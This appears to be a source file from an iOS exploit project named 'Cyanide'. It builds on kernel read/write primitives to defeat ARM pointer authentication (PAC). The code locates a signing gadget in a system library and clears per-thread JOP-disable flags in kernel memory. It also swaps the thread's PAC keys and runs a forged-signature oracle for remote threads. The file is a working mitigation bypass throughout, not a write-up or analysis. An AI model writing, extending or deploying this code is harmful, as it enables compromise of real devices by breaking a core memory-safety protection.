//
//  PAC.m
//  Cyanide
//
//  Created by seo on 4/4/26.
//
#import "PAC.h"
#import "RemoteCall.h"
#import "Thread.h"
#import "Exception.h"
#import "../../kexploit/kexploit_opa334.h"
#import "../../kexploit/kutils.h"
#import "../../kexploit/krw.h"
#import "../../kexploit/offsets.h"
#import "../../kexploit/terminus_bridge.h"

#import <Foundation/Foundation.h>
#import <dlfcn.h>
#import <pthread.h>
#import <mach/mach.h>

extern bool gIsPACSupported;

extern uint64_t g_RC_gadgetPacia;

uint64_t native_strip(uint64_t address)
{
    return address & 0x7fffffffffULL;
}

uint64_t pacia(uint64_t ptr, uint64_t modifier)
{
    uint64_t stripped = native_strip(ptr);
    uint64_t result = stripped;
    if (gIsPACSupported) {
        __asm__ volatile (
            "mov x16, %[ptr]\n"
            "mov x17, %[mod]\n"
            ".long 0xDAC10230\n"
            "mov %[ptr], x16\n"
            : [ptr] "+r"(result)
            : [mod] "r"(modifier)
            : "x16", "x17"
        );
    }
    return result;
}

uint64_t ptrauth_blend_discriminator_wrapper(uint64_t diver, uint64_t discriminator)
{
    return (diver & 0xFFFFFFFFFFFFULL) | discriminator;
}

uint64_t ptrauth_string_discriminator_special(const char *name)
{
    if (strcmp(name, "pc") == 0) return 0x7481000000000000ULL;
    if (strcmp(name, "lr") == 0) return 0x77d3000000000000ULL;
    if (strcmp(name, "sp") == 0) return 0xcbed000000000000ULL;
    if (strcmp(name, "fp") == 0) return 0x4517000000000000ULL;
    return 0;
}

__attribute__((naked)) static void pac_local_pacia_gadget(void)
{
    __asm__ volatile (
        ".long 0xDAC10230\n" // pacia x16, x17
        "mov x0, x16\n"
        "ret\n"
    );
}

uint64_t find_pacia_gadget(void)
{
    const uint32_t paciaGadgetOpcodes[] = {
        0xDAC10230,   // pacia x16, x17
        0xAA1003E0,   // mov x0, x16
        0xD65F03C0    // ret
    };
    void *sym = dlsym(RTLD_DEFAULT, "$sSwySWSnySiGciM");    //dsc's /usr/lib/swift/libswiftCore.dylib; Swift.UnsafeMutableRawBufferPointer.subscript.modify : (Swift.Range<Swift.Int>) -> Swift.UnsafeRawBufferPointer
    if (sym) {
        uint64_t symAddr = native_strip((uint64_t)sym);
        uint8_t *searchBase = (uint8_t *)(uintptr_t)symAddr;
        for (size_t offset = 0; offset + sizeof(paciaGadgetOpcodes) <= 0x1000; offset += 4) {
            if (memcmp(searchBase + offset, paciaGadgetOpcodes, sizeof(paciaGadgetOpcodes)) == 0) {
                return symAddr + offset;
            }
        }
    }
    return native_strip((uint64_t)(uintptr_t)&pac_local_pacia_gadget);
}

void pac_cleanup(mach_port_t pacThread, mach_port_t exceptionPort, void *stack)
{
    if (MACH_PORT_VALID(pacThread)) {
        thread_terminate(pacThread);
        mach_port_deallocate(mach_task_self_, pacThread);
    }
    destroy_exception_port(exceptionPort);
    if (stack)
        free(stack);
}

#define PAC_SIG_CACHE_CAP   128
#define PAC_KEY_CACHE_CAP   8

typedef struct {
    bool valid;
    uint64_t keyA;
    uint64_t keyB;
    uint64_t address;
    uint64_t modifier;
    uint64_t signedAddress;
} PacSigCacheEntry;

typedef struct {
    bool valid;
    uint64_t threadAddr;
    uint64_t keyA;
    uint64_t keyB;
} PacKeyCacheEntry;

static pthread_mutex_t g_pacCacheLock = PTHREAD_MUTEX_INITIALIZER;
static PacSigCacheEntry g_pacSigCache[PAC_SIG_CACHE_CAP];
static int g_pacSigCacheNext = 0;
static PacKeyCacheEntry g_pacKeyCache[PAC_KEY_CACHE_CAP];
static int g_pacKeyCacheNext = 0;
static bool g_pacOracleReady = false;
static uint32_t g_pacOracleClearFlagOff = 0;
static uint32_t g_pacOracleClearMask = 0x1U;
static uint32_t g_pacOracleClearFlagOff2 = 0;
static uint32_t g_pacOracleClearMask2 = 0;
static char g_pacLastProbeDiag[128] = "";

const char *pac_last_probe_diag(void)
{
    return g_pacLastProbeDiag;
}

bool pac_is_local_active(void)
{
    if (!gIsPACSupported) {
        return false;
    }
    const uint64_t testPtr = 0x12340000ULL;
    uint64_t sig = pacia(testPtr, 0);
    return (sig != testPtr && sig != 0);
}

bool pac_remote_oracle_ready(void)
{
    return pac_is_local_active() || g_pacOracleReady;
}

static bool pac_slot_aliases_known_field(uint32_t flagOff)
{
    return (flagOff == off_thread_machine_contextdata ||
            flagOff == off_thread_machine_upcb ||
            flagOff == off_thread_machine_kstackptr ||
            flagOff == off_thread_machine_rop_pid ||
            flagOff == off_thread_machine_jop_pid ||
            flagOff == off_thread_options);
}

static bool pac_clear_slot_mask(uint64_t threadAddr, uint32_t flagOff, uint32_t clearMask, const char *diagLabel)
{
    if (flagOff == 0 || clearMask == 0) {
        return true;
    }
    uint64_t alignedQ = kread64(threadAddr + (flagOff & ~7ULL));
    if (is_kaddr_valid(alignedQ)) {
        if (diagLabel) {
            snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "%s:kaddr", diagLabel);
        }
        return false;
    }
    uint32_t pf = kread32(threadAddr + flagOff);
    if ((pf & clearMask) == 0) {
        if (diagLabel) {
            snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "%s:m0=0x%x", diagLabel, pf);
        }
        return false;
    }
    kwrite32(threadAddr + flagOff, pf & ~clearMask);
    return true;
}

static bool pac_run_oracle_with_keys(uint32_t clearFlagOff1, uint32_t clearMask1,
                                     uint32_t clearFlagOff2, uint32_t clearMask2,
                                     uint64_t keyA, uint64_t keyB, uint64_t *outSigned)
{
    if (outSigned) *outSigned = 0;
    char slotTag[36];
    if (clearFlagOff2 != 0 && clearMask2 != 0) {
        snprintf(slotTag, sizeof(slotTag), "0x%x+%x", clearFlagOff1, clearFlagOff2);
    } else {
        snprintf(slotTag, sizeof(slotTag), "0x%x/%x", clearFlagOff1, clearMask1);
    }

    if (!g_RC_gadgetPacia) {
        g_RC_gadgetPacia = find_pacia_gadget();
        if (!g_RC_gadgetPacia) {
            snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "%s:nogadget", slotTag);
            return false;
        }
    }

    mach_port_t pacThread = MACH_PORT_NULL;
    kern_return_t kr = thread_create(mach_task_self_, &pacThread);
    if (kr != KERN_SUCCESS || !MACH_PORT_VALID(pacThread)) {
        snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "%s:tc=0x%x", slotTag, kr);
        return false;
    }

    void *stack = malloc(0x4000);
    if (!stack) {
        pac_cleanup(pacThread, MACH_PORT_NULL, NULL);
        snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "%s:nomem", slotTag);
        return false;
    }
    memset(stack, 0, 0x4000);

    arm_thread_state64_internal state;
    memset(&state, 0, sizeof(state));
    state.__sp = (uint64_t)(uintptr_t)stack + 0x2000;
    state.__pc = pacia(g_RC_gadgetPacia, ptrauth_string_discriminator("pc"));
    state.__lr = pacia(0x401, ptrauth_string_discriminator("lr"));

    const uint64_t testPtr = 0x12340000ULL;
    state.__x[0] = 0;
    state.__x[1] = testPtr;
    state.__x[2] = 0;
    state.__x[3] = (uint64_t)pacThread;
    state.__x[16] = testPtr;
    state.__x[17] = 0;

    mach_port_t exceptionPort = create_exception_port();
    if (!exceptionPort ||
        thread_set_exception_ports(pacThread, EXC_MASK_BAD_ACCESS, exceptionPort,
                                     EXCEPTION_STATE | MACH_EXCEPTION_CODES,
                                     ARM_THREAD_STATE64) != KERN_SUCCESS) {
        snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "%s:excp", slotTag);
        pac_cleanup(pacThread, exceptionPort, stack);
        return false;
    }

    uint64_t pacThreadAddr = task_get_ipc_port_kobject(task_self(), pacThread);
    if (!is_kaddr_valid(pacThreadAddr) ||
        !thread_set_state_wrapper(pacThread, pacThreadAddr, &state)) {
        snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "%s:setst", slotTag);
        pac_cleanup(pacThread, exceptionPort, stack);
        return false;
    }

    if (!pac_clear_slot_mask(pacThreadAddr, clearFlagOff1, clearMask1, slotTag) ||
        !pac_clear_slot_mask(pacThreadAddr, clearFlagOff2, clearMask2, slotTag)) {
        pac_cleanup(pacThread, exceptionPort, stack);
        return false;
    }

    thread_set_pac_keys(pacThreadAddr, keyA, keyB);

    kr = thread_resume(pacThread);
    if (kr != KERN_SUCCESS) {
        snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "%s:rsm=0x%x", slotTag, kr);
        pac_cleanup(pacThread, exceptionPort, stack);
        return false;
    }

    ExceptionMessage exc;
    memset(&exc, 0, sizeof(exc));
    bool got = wait_exception(exceptionPort, &exc, 250, false);
    uint64_t x16 = got ? exc.threadState.__x[16] : 0;
    uint64_t excPC = got ? native_strip(exc.threadState.__pc) : 0;
    uint64_t excCode2 = got ? exc.codeSecond : 0;
    pac_cleanup(pacThread, exceptionPort, stack);

    if (!got) {
        snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "%s:wait", slotTag);
        return false;
    }
    if (outSigned) *outSigned = x16;
    bool signedOk = (x16 != 0 && x16 != testPtr && native_strip(x16) == testPtr);
    if (!signedOk) {
        snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "%s:nosig=%llx@%llx/%llx",
                 slotTag, (unsigned long long)x16,
                 (unsigned long long)excPC, (unsigned long long)excCode2);
    }
    return signedOk;
}

bool pac_probe_ios17_slot_pair(uint32_t flagOff1, uint32_t clearMask1, uint32_t flagOff2, uint32_t clearMask2)
{
    g_pacLastProbeDiag[0] = '\0';
    if (!gIsPACSupported || terminus_is_active()) {
        return false;
    }
    if (pac_is_local_active()) {
        g_pacOracleReady = true;
        g_pacOracleClearFlagOff = 0;
        g_pacOracleClearMask = 0;
        g_pacOracleClearFlagOff2 = 0;
        g_pacOracleClearMask2 = 0;
        return true;
    }
    if (flagOff1 < 0x40U || clearMask1 == 0 ||
        off_thread_machine_rop_pid == 0 || off_thread_machine_rop_pid == 0xdeaddead ||
        off_thread_machine_jop_pid == 0 || off_thread_machine_jop_pid == 0xdeaddead) {
        snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "0x%x:nopid", flagOff1);
        return false;
    }
    if (flagOff2 == flagOff1 && clearMask2 != 0) {
        clearMask1 |= clearMask2;
        flagOff2 = 0;
        clearMask2 = 0;
    }
    if (pac_slot_aliases_known_field(flagOff1) ||
        (flagOff2 != 0 && (flagOff2 < 0x40U || clearMask2 == 0 || pac_slot_aliases_known_field(flagOff2)))) {
        return false;
    }

    uint64_t sig1 = 0, sig2 = 0;
    const uint64_t kA1 = 0x1122334455667788ULL;
    const uint64_t kA2 = kA1 ^ 0x1000000000000001ULL;
    const uint64_t kB1 = 0x2233445566778899ULL;
    const uint64_t kB2 = kB1 ^ 0x1000000000000001ULL;
    if (pac_run_oracle_with_keys(flagOff1, clearMask1, flagOff2, clearMask2, kA1, kB1, &sig1) &&
        pac_run_oracle_with_keys(flagOff1, clearMask1, flagOff2, clearMask2, kA2, kB2, &sig2)) {
        if (sig1 != sig2) {
            g_pacOracleClearFlagOff = flagOff1;
            g_pacOracleClearMask = clearMask1;
            g_pacOracleClearFlagOff2 = flagOff2;
            g_pacOracleClearMask2 = clearMask2;
            g_pacOracleReady = true;
            return true;
        }
        snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "0x%x:eq=0x%llx",
                 flagOff1, (unsigned long long)sig1);
    }
    return false;
}

bool pac_probe_ios17_slot_with_mask(uint32_t flagOff, uint32_t clearMask)
{
    return pac_probe_ios17_slot_pair(flagOff, clearMask, 0, 0);
}

bool pac_probe_disable_user_jop_candidates(const uint32_t *offs, const uint32_t *masks, int count,
                                           uint32_t *outOff, uint32_t *outMask)
{
    if (outOff) *outOff = 0;
    if (outMask) *outMask = 0;
    g_pacLastProbeDiag[0] = '\0';

    if (!gIsPACSupported || terminus_is_active() || pac_is_local_active()) {
        return false;
    }
    if (!offs || !masks || count <= 0) {
        snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "tss:empty");
        return false;
    }

    mach_port_t pacThread = MACH_PORT_NULL;
    kern_return_t kr = thread_create(mach_task_self_, &pacThread);
    if (kr != KERN_SUCCESS || !MACH_PORT_VALID(pacThread)) {
        snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "tss:tc=0x%x", kr);
        return false;
    }

    uint64_t pacThreadAddr = task_get_ipc_port_kobject(task_self(), pacThread);
    if (!is_kaddr_valid(pacThreadAddr)) {
        snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "tss:kobj");
        pac_cleanup(pacThread, MACH_PORT_NULL, NULL);
        return false;
    }

    arm_thread_state64_internal baseState;
    memset(&baseState, 0, sizeof(baseState));
    mach_msg_type_number_t stateCnt = ARM_THREAD_STATE64_COUNT;
    kr = thread_get_state(pacThread, ARM_THREAD_STATE64, (thread_state_t)&baseState, &stateCnt);
    if (kr != KERN_SUCCESS) {
        memset(&baseState, 0, sizeof(baseState));
    }
    if (baseState.__sp < 0x100000000ULL) {
        baseState.__sp = 0x100002000ULL;
    }

    // Baseline check: on an arm64 caller, XNU allows thread_set_state onto our
    // own thread only while DISABLE_USER_JOP remains set on pacThread.
    arm_thread_state64_internal testState = baseState;
    kern_return_t baseKr = thread_set_state(pacThread, ARM_THREAD_STATE64,
                                            (thread_state_t)&testState, ARM_THREAD_STATE64_COUNT);
    if (baseKr != KERN_SUCCESS) {
        snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "tss:base=0x%x", baseKr);
        pac_cleanup(pacThread, MACH_PORT_NULL, NULL);
        return false;
    }

    int tested = 0;
    for (int i = 0; i < count; i++) {
        uint32_t off = offs[i];
        uint32_t mask = masks[i];
        if (off < 0x40U || (off & 3U) != 0 || mask == 0 || __builtin_popcount(mask) != 1 ||
            pac_slot_aliases_known_field(off)) {
            continue;
        }
        uint64_t q = kread64(pacThreadAddr + (off & ~7ULL));
        if (is_kaddr_valid(q)) {
            continue;
        }
        uint32_t orig = kread32(pacThreadAddr + off);
        if ((orig & mask) != mask) {
            continue;
        }
        tested++;

        kwrite32(pacThreadAddr + off, orig & ~mask);
        testState = baseState;
        kern_return_t clearKr = thread_set_state(pacThread, ARM_THREAD_STATE64,
                                                 (thread_state_t)&testState, ARM_THREAD_STATE64_COUNT);
        kwrite32(pacThreadAddr + off, orig);

        if (clearKr == KERN_PROTECTION_FAILURE) {
            testState = baseState;
            kern_return_t restKr = thread_set_state(pacThread, ARM_THREAD_STATE64,
                                                    (thread_state_t)&testState, ARM_THREAD_STATE64_COUNT);
            if (restKr == KERN_SUCCESS) {
                if (outOff) *outOff = off;
                if (outMask) *outMask = mask;
                snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "tss=0x%x/%x", off, mask);
                pac_cleanup(pacThread, MACH_PORT_NULL, NULL);
                return true;
            }
            snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "0x%x/%x:rest=0x%x", off, mask, restKr);
        }
    }

    if (g_pacLastProbeDiag[0] == '\0') {
        snprintf(g_pacLastProbeDiag, sizeof(g_pacLastProbeDiag), "tss:miss(n=%d)", tested);
    }
    pac_cleanup(pacThread, MACH_PORT_NULL, NULL);
    return false;
}

bool pac_probe_disable_user_jop_slot(uint32_t flagOff, uint32_t bitMask)
{
    uint32_t verifiedOff = 0;
    uint32_t verifiedMask = 0;
    return pac_probe_disable_user_jop_candidates(&flagOff, &bitMask, 1, &verifiedOff, &verifiedMask) &&
           verifiedOff == flagOff && verifiedMask == bitMask;
}

void pac_invalidate_thread_keys(void)
{
    pthread_mutex_lock(&g_pacCacheLock);
    memset(g_pacKeyCache, 0, sizeof(g_pacKeyCache));
    g_pacKeyCacheNext = 0;
    pthread_mutex_unlock(&g_pacCacheLock);
}

static bool pac_lookup_thread_keys(uint64_t remoteThreadAddr, uint64_t *outKeyA, uint64_t *outKeyB)
{
    if (!is_kaddr_valid(remoteThreadAddr) || !outKeyA || !outKeyB) return false;
    if (off_thread_machine_rop_pid == 0 || off_thread_machine_rop_pid == 0xdeaddead ||
        off_thread_machine_jop_pid == 0 || off_thread_machine_jop_pid == 0xdeaddead) {
        return false;
    }
    pthread_mutex_lock(&g_pacCacheLock);
    for (int i = 0; i < PAC_KEY_CACHE_CAP; i++) {
        if (g_pacKeyCache[i].valid && g_pacKeyCache[i].threadAddr == remoteThreadAddr) {
            *outKeyA = g_pacKeyCache[i].keyA;
            *outKeyB = g_pacKeyCache[i].keyB;
            pthread_mutex_unlock(&g_pacCacheLock);
            return true;
        }
    }
    pthread_mutex_unlock(&g_pacCacheLock);

    uint64_t keyA = thread_get_rop_pid(remoteThreadAddr);
    uint64_t keyB = thread_get_jop_pid(remoteThreadAddr);

    pthread_mutex_lock(&g_pacCacheLock);
    g_pacKeyCache[g_pacKeyCacheNext].valid = true;
    g_pacKeyCache[g_pacKeyCacheNext].threadAddr = remoteThreadAddr;
    g_pacKeyCache[g_pacKeyCacheNext].keyA = keyA;
    g_pacKeyCache[g_pacKeyCacheNext].keyB = keyB;
    g_pacKeyCacheNext = (g_pacKeyCacheNext + 1) % PAC_KEY_CACHE_CAP;
    pthread_mutex_unlock(&g_pacCacheLock);

    *outKeyA = keyA;
    *outKeyB = keyB;
    return true;
}

uint64_t remote_pac(uint64_t remoteThreadAddr, uint64_t address, uint64_t modifier) {
    if(!gIsPACSupported)
        return address;
    if (!remoteThreadAddr)
        return 0;

    if(!g_RC_gadgetPacia) {
        uint64_t gadgetAddr = find_pacia_gadget();
        if(gadgetAddr == 0) {
            printf("[%s:%d] find_pacia_gadget failed\n", __FUNCTION__, __LINE__);
            return 0;
        }
        g_RC_gadgetPacia = gadgetAddr;
    }

    address = native_strip(address);

    uint64_t keyA = 0, keyB = 0;
    if (!pac_lookup_thread_keys(remoteThreadAddr, &keyA, &keyB)) {
        return 0;
    }

    pthread_mutex_lock(&g_pacCacheLock);
    for (int i = 0; i < PAC_SIG_CACHE_CAP; i++) {
        if (g_pacSigCache[i].valid &&
            g_pacSigCache[i].keyA == keyA &&
            g_pacSigCache[i].keyB == keyB &&
            g_pacSigCache[i].address == address &&
            g_pacSigCache[i].modifier == modifier) {
            uint64_t cached = g_pacSigCache[i].signedAddress;
            pthread_mutex_unlock(&g_pacCacheLock);
            return cached;
        }
    }
    pthread_mutex_unlock(&g_pacCacheLock);

    mach_port_t pacThread = MACH_PORT_NULL;
    kern_return_t kr = thread_create(mach_task_self_, &pacThread);
    if(kr != KERN_SUCCESS) {
        printf("[%s:%d] thread_create failed, kr = %s (0x%x)\n", __FUNCTION__, __LINE__, mach_error_string(kr), kr);
        return 0;
    }

    void* stack = malloc(0x4000);
    if (!stack) {
        pac_cleanup(pacThread, MACH_PORT_NULL, NULL);
        return 0;
    }
    memset(stack, 0, 0x4000);
    uint64_t sp = (uint64_t)(uintptr_t)stack + 0x2000;

    arm_thread_state64_internal state;
    memset(&state, 0, sizeof(state));
    state.__sp = sp;
    state.__pc = pacia(g_RC_gadgetPacia, ptrauth_string_discriminator("pc"));
    state.__lr = pacia(0x401, ptrauth_string_discriminator("lr"));

    state.__x[0]  = 0;
    state.__x[1]  = address;
    state.__x[2]  = modifier;
    state.__x[3]  = (uint64_t)pacThread;
    state.__x[16] = address;
    state.__x[17] = modifier;

    mach_port_t exceptionPort = create_exception_port();
    if (!exceptionPort) {
        printf("[%s:%d] create_exception_port failed\n", __FUNCTION__, __LINE__);
        pac_cleanup(pacThread, MACH_PORT_NULL, stack);
        return 0;
    }

    kr = thread_set_exception_ports(pacThread,
                                    EXC_MASK_BAD_ACCESS,
                                    exceptionPort,
                                    EXCEPTION_STATE | MACH_EXCEPTION_CODES,
                                    ARM_THREAD_STATE64);
    if (kr != KERN_SUCCESS) {
        printf("[%s:%d] thread_set_exception_ports failed: 0x%x (%s)\n", __FUNCTION__, __LINE__, kr, mach_error_string(kr));
        pac_cleanup(pacThread, exceptionPort, stack);
        return 0;
    }

    uint64_t pacThreadAddr = task_get_ipc_port_kobject(task_self(), pacThread);
    if (!is_kaddr_valid(pacThreadAddr)) {
        printf("[%s:%d] task_get_ipc_port_kobject failed\n", __FUNCTION__, __LINE__);
        pac_cleanup(pacThread, exceptionPort, stack);
        return 0;
    }

    if (!thread_set_state_wrapper(pacThread, pacThreadAddr, &state)) {
        printf("[%s:%d] thread_set_state_wrapper failed\n", __FUNCTION__, __LINE__);
        pac_cleanup(pacThread, exceptionPort, stack);
        return 0;
    }

    if (g_pacOracleReady) {
        if (!pac_clear_slot_mask(pacThreadAddr, g_pacOracleClearFlagOff, g_pacOracleClearMask, NULL) ||
            !pac_clear_slot_mask(pacThreadAddr, g_pacOracleClearFlagOff2, g_pacOracleClearMask2, NULL)) {
            printf("[%s:%d] pac_clear_slot_mask failed for remote_pac\n", __FUNCTION__, __LINE__);
            pac_cleanup(pacThread, exceptionPort, stack);
            return 0;
        }
    } else if (!pac_is_local_active()) {
        printf("[%s:%d] remote_pac refused: PAC oracle not active\n", __FUNCTION__, __LINE__);
        pac_cleanup(pacThread, exceptionPort, stack);
        return 0;
    }

    thread_set_pac_keys(pacThreadAddr, keyA, keyB);

    kr = thread_resume(pacThread);
    if (kr != KERN_SUCCESS) {
        printf("[%s:%d] thread_resume failed: 0x%x (%s)\n", __FUNCTION__, __LINE__, kr, mach_error_string(kr));
        pac_cleanup(pacThread, exceptionPort, stack);
        return 0;
    }

    ExceptionMessage exc;
    memset(&exc, 0, sizeof(exc));

    if (!wait_exception(exceptionPort, &exc, 250, false)) {
        printf("[%s:%d] wait_exception failed\n", __FUNCTION__, __LINE__);
        pac_cleanup(pacThread, exceptionPort, stack);
        return 0;
    }

    uint64_t signedAddress = exc.threadState.__x[16];

    pac_cleanup(pacThread, exceptionPort, stack);

    if (signedAddress == 0 || signedAddress == (uint64_t)-1 || signedAddress == address) {
        printf("[%s:%d] remote_pac produced invalid/unsigned result=0x%llx for addr=0x%llx\n",
               __FUNCTION__, __LINE__, (unsigned long long)signedAddress, (unsigned long long)address);
        return 0;
    }

    pthread_mutex_lock(&g_pacCacheLock);
    g_pacSigCache[g_pacSigCacheNext].valid = true;
    g_pacSigCache[g_pacSigCacheNext].keyA = keyA;
    g_pacSigCache[g_pacSigCacheNext].keyB = keyB;
    g_pacSigCache[g_pacSigCacheNext].address = address;
    g_pacSigCache[g_pacSigCacheNext].modifier = modifier;
    g_pacSigCache[g_pacSigCacheNext].signedAddress = signedAddress;
    g_pacSigCacheNext = (g_pacSigCacheNext + 1) % PAC_SIG_CACHE_CAP;
    pthread_mutex_unlock(&g_pacCacheLock);

    return signedAddress;
}

bool pac_verify_jop_offset_causal(uint64_t remoteThreadAddr, uint32_t candRopOff, uint32_t candJopOff,
                                  const char **outStage, int *outKr, uint64_t *outMutX16, uint64_t *outCtrl) {
    if (outStage) *outStage = "precheck";
    if (outKr) *outKr = 0;
    if (outMutX16) *outMutX16 = 0;
    if (outCtrl) *outCtrl = 0;

    if (!gIsPACSupported || !is_kaddr_valid(remoteThreadAddr) ||
        candRopOff == 0 || candJopOff == 0 || candRopOff == candJopOff) {
        return false;
    }

    if (!g_RC_gadgetPacia) {
        uint64_t gadgetAddr = find_pacia_gadget();
        if (!gadgetAddr) {
            if (outStage) *outStage = "no_gadget";
            return false;
        }
        g_RC_gadgetPacia = gadgetAddr;
    }

    uint64_t savedRop = off_thread_machine_rop_pid;
    uint64_t savedJop = off_thread_machine_jop_pid;
    off_thread_machine_rop_pid = candRopOff;
    off_thread_machine_jop_pid = candJopOff;
    pac_invalidate_thread_keys();

    uint64_t keyA = kread64(remoteThreadAddr + candRopOff);
    uint64_t keyB = kread64(remoteThreadAddr + candJopOff);
    if (!keyA || !keyB || keyA == (uint64_t)-1 || keyB == (uint64_t)-1) {
        if (outStage) *outStage = "bad_keys";
        off_thread_machine_rop_pid = (uint32_t)savedRop;
        off_thread_machine_jop_pid = (uint32_t)savedJop;
        return false;
    }

    const uint64_t testPtr = 0x12340000ULL;
    uint64_t expectedSig = pacia(testPtr, 0);
    if (expectedSig == testPtr || expectedSig == 0) {
        if (outStage) *outStage = "no_local_pac";
        off_thread_machine_rop_pid = (uint32_t)savedRop;
        off_thread_machine_jop_pid = (uint32_t)savedJop;
        return false;
    }

    mach_port_t pacThread = MACH_PORT_NULL;
    kern_return_t kr = thread_create(mach_task_self_, &pacThread);
    if (kr != KERN_SUCCESS || !MACH_PORT_VALID(pacThread)) {
        if (outStage) *outStage = "thread_create";
        if (outKr) *outKr = kr;
        off_thread_machine_rop_pid = (uint32_t)savedRop;
        off_thread_machine_jop_pid = (uint32_t)savedJop;
        return false;
    }
    void *stack = malloc(0x4000);
    if (!stack) {
        if (outStage) *outStage = "malloc";
        pac_cleanup(pacThread, MACH_PORT_NULL, NULL);
        off_thread_machine_rop_pid = (uint32_t)savedRop;
        off_thread_machine_jop_pid = (uint32_t)savedJop;
        return false;
    }
    memset(stack, 0, 0x4000);

    arm_thread_state64_internal state;
    memset(&state, 0, sizeof(state));
    state.__sp = (uint64_t)(uintptr_t)stack + 0x2000;
    state.__pc = pacia(g_RC_gadgetPacia, ptrauth_string_discriminator("pc"));
    state.__lr = pacia(0x401, ptrauth_string_discriminator("lr"));
    state.__x[16] = testPtr;
    state.__x[17] = 0;

    mach_port_t exceptionPort = create_exception_port();
    if (!exceptionPort ||
        (kr = thread_set_exception_ports(pacThread, EXC_MASK_BAD_ACCESS, exceptionPort,
                                         EXCEPTION_STATE | MACH_EXCEPTION_CODES,
                                         ARM_THREAD_STATE64)) != KERN_SUCCESS) {
        if (outStage) *outStage = "set_exc_port";
        if (outKr) *outKr = kr;
        pac_cleanup(pacThread, exceptionPort, stack);
        off_thread_machine_rop_pid = (uint32_t)savedRop;
        off_thread_machine_jop_pid = (uint32_t)savedJop;
        return false;
    }

    uint64_t pacThreadAddr = task_get_ipc_port_kobject(task_self(), pacThread);
    if (!is_kaddr_valid(pacThreadAddr)) {
        if (outStage) *outStage = "pac_kobj";
        pac_cleanup(pacThread, exceptionPort, stack);
        off_thread_machine_rop_pid = (uint32_t)savedRop;
        off_thread_machine_jop_pid = (uint32_t)savedJop;
        return false;
    }
    if (!thread_set_state_wrapper(pacThread, pacThreadAddr, &state)) {
        if (outStage) *outStage = "set_state";
        pac_cleanup(pacThread, exceptionPort, stack);
        off_thread_machine_rop_pid = (uint32_t)savedRop;
        off_thread_machine_jop_pid = (uint32_t)savedJop;
        return false;
    }

    // Mutating candidate jop_pid (APIAKey) must alter execution of pacia x16,x17 on
    // pacThread: either __pc auth traps early leaving __x[16] == testPtr, or the
    // context-switched APIAKey produces a distinct valid signature on testPtr.
    thread_set_pac_keys(pacThreadAddr, keyA, keyB ^ 0x1000000000000001ULL);

    bool mutatedObserved = false;
    kr = thread_resume(pacThread);
    if (kr != KERN_SUCCESS) {
        if (outStage) *outStage = "resume";
        if (outKr) *outKr = kr;
        pac_cleanup(pacThread, exceptionPort, stack);
        off_thread_machine_rop_pid = (uint32_t)savedRop;
        off_thread_machine_jop_pid = (uint32_t)savedJop;
        return false;
    }
    ExceptionMessage exc;
    memset(&exc, 0, sizeof(exc));
    if (!wait_exception(exceptionPort, &exc, 150, false)) {
        if (outStage) *outStage = "wait_exc_timeout";
        pac_cleanup(pacThread, exceptionPort, stack);
        off_thread_machine_rop_pid = (uint32_t)savedRop;
        off_thread_machine_jop_pid = (uint32_t)savedJop;
        return false;
    }
    uint64_t mutX16 = exc.threadState.__x[16];
    if (outMutX16) *outMutX16 = mutX16;
    mutatedObserved = (mutX16 != 0 && mutX16 != expectedSig && native_strip(mutX16) == testPtr);
    pac_cleanup(pacThread, exceptionPort, stack);

    if (!mutatedObserved) {
        if (outStage) *outStage = "mutated_unchanged";
        off_thread_machine_rop_pid = (uint32_t)savedRop;
        off_thread_machine_jop_pid = (uint32_t)savedJop;
        pac_invalidate_thread_keys();
        return false;
    }

    pac_invalidate_thread_keys();
    uint64_t controlSig = remote_pac(remoteThreadAddr, testPtr, 0);
    if (outCtrl) *outCtrl = controlSig;
    if (controlSig != expectedSig) {
        if (outStage) *outStage = "ctrl_mismatch";
        off_thread_machine_rop_pid = (uint32_t)savedRop;
        off_thread_machine_jop_pid = (uint32_t)savedJop;
        pac_invalidate_thread_keys();
        return false;
    }
    if (outStage) *outStage = "ok";
    return true;
}
